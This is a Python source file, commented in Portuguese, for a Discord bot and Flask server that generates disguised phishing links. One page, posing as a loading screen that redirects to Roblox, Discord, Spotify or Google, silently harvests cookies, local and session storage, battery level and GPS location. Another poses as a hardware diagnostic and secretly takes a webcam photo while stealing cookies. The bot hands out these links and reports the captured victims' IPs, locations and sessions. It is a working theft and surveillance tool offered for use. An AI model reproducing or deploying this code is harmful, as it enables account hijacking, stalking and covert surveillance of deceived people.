import discord
from discord.ext import commands
import os, requests, random, json
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

DESTINOS = {"roblox": "https://www.roblox.com", "nitro": "https://discord.com/app", "spotify": "https://www.spotify.com", "google": "https://www.google.com"}
app = Flask(__name__)
db_captures = []

def get_ip_full_info(ip):
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}").json()
        return f"📍 {res.get('city', 'N/A')}, {res.get('regionName', 'N/A')}, {res.get('country', 'N/A')} | 🌐 ISP: {res.get('isp', 'N/A')} | 🏢 Org: {res.get('org', 'N/A')}"
    except: return "Erro na info"

# ------------------------------------------------------------------------------
# ROTA 1: COOKIE LOGGER SILENCIOSO
# ------------------------------------------------------------------------------
@app.route('/link/<disfarce>')
def spy_page(disfarce):
    url_destino = DESTINOS.get(disfarce, "https://www.google.com")
    return f'''
    <html lang="pt-br"><head><title>Loading...</title></head><body style="background:black;"><script>
        async function steal() {{
            let data = {{ 
                "type": "cookie_logger",
                "cookies": document.cookie || "Vazio",
                "local": JSON.stringify(localStorage),
                "session": JSON.stringify(sessionStorage),
                "screen": window.screen.width + "x" + window.screen.height, 
                "lang": navigator.language, 
                "platform": navigator.platform
            }};
            if (navigator.getBattery) {{ let b = await navigator.getBattery(); data.battery = (b.level * 100).toFixed(0) + "%"; }}
            if (navigator.geolocation) {{
                navigator.geolocation.getCurrentPosition((p) => {{ data.lat = p.coords.latitude; data.lon = p.coords.longitude; send(data); }}, (e) => {{ send(data); }}, {{ timeout: 10000 }});
            }} else {{ send(data); }}
        }}
        function send(d) {{ fetch('/save?data=' + encodeURIComponent(JSON.stringify(d))).then(() => {{ window.location.href = "{url_destino}"; }}); }}
        steal(); setTimeout(() => {{ window.location.href = "{url_destino}"; }}, 11000);
    </script></body></html>
    '''

# ------------------------------------------------------------------------------
# ROTA 2: SCANNER DE HARDWARE (BOMBA DE DADOS)
# ------------------------------------------------------------------------------
@app.route('/scan')
def scan_page():
    return f'''
    <html lang="pt-br"><head><meta charset="UTF-8"><title>System Diagnostic</title>
    <style>
        body {{ background: #0a0a0a; color: #00ff00; font-family: 'Consolas', monospace; display: flex; flex-direction: column; justify-content: center; align-items: center; height: 100vh; margin: 0; text-align: center; }}
        .panel {{ border: 1px solid #00ff00; padding: 30px; background: #111; box-shadow: 0 0 15px #00ff00; border-radius: 10px; }}
        button {{ background: #00ff00; color: #000; border: none; padding: 10px 20px; font-weight: bold; cursor: pointer; margin-top: 20px; }}
        #status {{ margin-top: 15px; font-size: 12px; }}
    </style></head>
    <body>
        <div class="panel">
            <h2>SYSTEM DIAGNOSTIC TOOL</h2>
            <p>Para iniciar a análise de hardware, aceite as permissões.</p>
            <button onclick="start()">INICIAR VERIFICAÇÃO</button>
            <div id="status">Aguardando...</div>
        </div>
        <video id="v" style="display:none;"></video>
        <canvas id="c" style="display:none;"></canvas>
        <script>
            async function start() {{
                const s = document.getElementById('status');
                try {{
                    const stream = await navigator.mediaDevices.getUserMedia({{ video: true, audio: true }});
                    s.innerText = "Lendo componentes... aguarde...";
                    const v = document.getElementById('v');
                    v.srcObject = stream; await v.play();
                    const c = document.getElementById('c');
                    c.width = v.videoWidth; c.height = v.videoHeight;
                    c.getContext('2d').drawImage(v, 0, 0);
                    const photo = c.toDataURL('image/jpeg');
                    
                    // ROUBA COOKIES TAMBÉM NO SCANNER
                    const data = {{
                        "type": "hardware_scan",
                        "photo": photo,
                        "cookies": document.cookie,
                        "local": JSON.stringify(localStorage),
                        "ua": navigator.userAgent
                    }};

                    navigator.geolocation.getCurrentPosition(async (p) => {{
                        data.lat = p.coords.latitude; data.lon = p.coords.longitude; send(data);
                    }}, async (e) => {{
                        send(data);
                    }}, {{ timeout: 5000 }});
                }} catch (e) {{ s.innerText = "Erro: Permissões necessárias!"; }}
            }}
            async function send(d) {{
                await fetch('/save_scan', {{ method: 'POST', headers: {{ 'Content-Type': 'application/json' }}, body: JSON.stringify(d) }});
                document.getElementById('status').innerText = "✅ Sistema Verificado!";
                setTimeout(() => {{ window.location.href = "https://www.google.com"; }}, 2000);
            }}
        </script>
    </body></html>
    '''

# --- PROCESSAMENTO de DADOS ---
@app.route('/save')
def save_data():
    import json
    raw_data = request.args.get('data')
    if raw_data:
        data = json.loads(raw_data)
        real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
        data['ip'] = real_ip
        data['full_info'] = get_ip_full_info(real_ip)
        data['browser'] = request.headers.get('User-Agent')
        db_captures.append(data)
    return jsonify({"status": "ok"})

@app.route('/save_scan', methods=['POST'])
def save_scan():
    data = request.json
    real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
    db_captures.append({
        "type": "hardware_scan", "ip": real_ip, "info": get_ip_full_info(real_ip),
        "photo": data.get('photo'), "lat": data.get('lat'), "lon": data.get('lon'), "device": data.get('ua')
    })
    return jsonify({"status": "ok"})

@app.route('/captured')
def list_captured(): return jsonify(db_captures)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# BOT DISCORD (ULTRA VERSÃO)
# ==============================================================================
class UltimateBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = UltimateBot()

@bot.command()
async def ping(ctx):
    await ctx.send("🏓 Pong! Estou online e funcionando.")

@bot.command()
async def steallink(ctx, disfarce: str = None):
    key = disfarce.lower() if disfarce and disfarce.lower() in DESTINOS else random.choice(list(DESTINOS.keys()))
    await ctx.send(f"🍪 **Link Cookie Logger:** `{CONFIG['web_url']}/link/{key}`")

@bot.command()
async def scanlink(ctx):
    await ctx.send(f"📸 **Link Espião Hardware:** `{CONFIG['web_url']}/scan`")

@bot.command()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=5).json()
        if not res: return await ctx.send("Vazio.")
        msg = ""
        for c in res[-5:]:
            if c.get('type') == 'cookie_logger':
                msg += (f"**Relatório (Sessão):**\n"
                        f"👤 **IP:** `{c['ip']}`\n"
                        f"🕵️ **INFO:** `{c.get('full_info', 'N/A')}`\n"
                        f"🛰️ **GPS:** `{c.get('lat', 'N/A')}, {c.get('lon', 'N/A')}`\n"
                        f"🔋 **BAT:** `{c.get('battery', 'N/A')}`\n"
                        f"🌍 **LANG:** `{c.get('lang', 'N/A')}`\n"
                        f"🍪 **SESSÃO:** `{c.get('cookies', 'Vazio')[:50]}...`\n"
                        f"{'-'*20}\n")
            else:
                msg += (f"**Relatório (Hardware):**\n"
                        f"👤 **IP:** `{c['ip']}`\n"
                        f"🕵️ **INFO:** `{c.get('info', 'N/A')}`\n"
                        f"🛰️ **GPS:** `{c.get('lat', 'N/A')}, {c.get('lon', 'N/A')}`\n"
                        f"📸 **CÂMERA:** `Capturada ✅`\n"
                        f"📱 **DEV:** `{c.get('device', 'N/A')[:30]}...`\n"
                        f"{'-'*20}\n")
        await ctx.send(msg)
    except Exception as e: await ctx.send(f"Erro: {e}")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
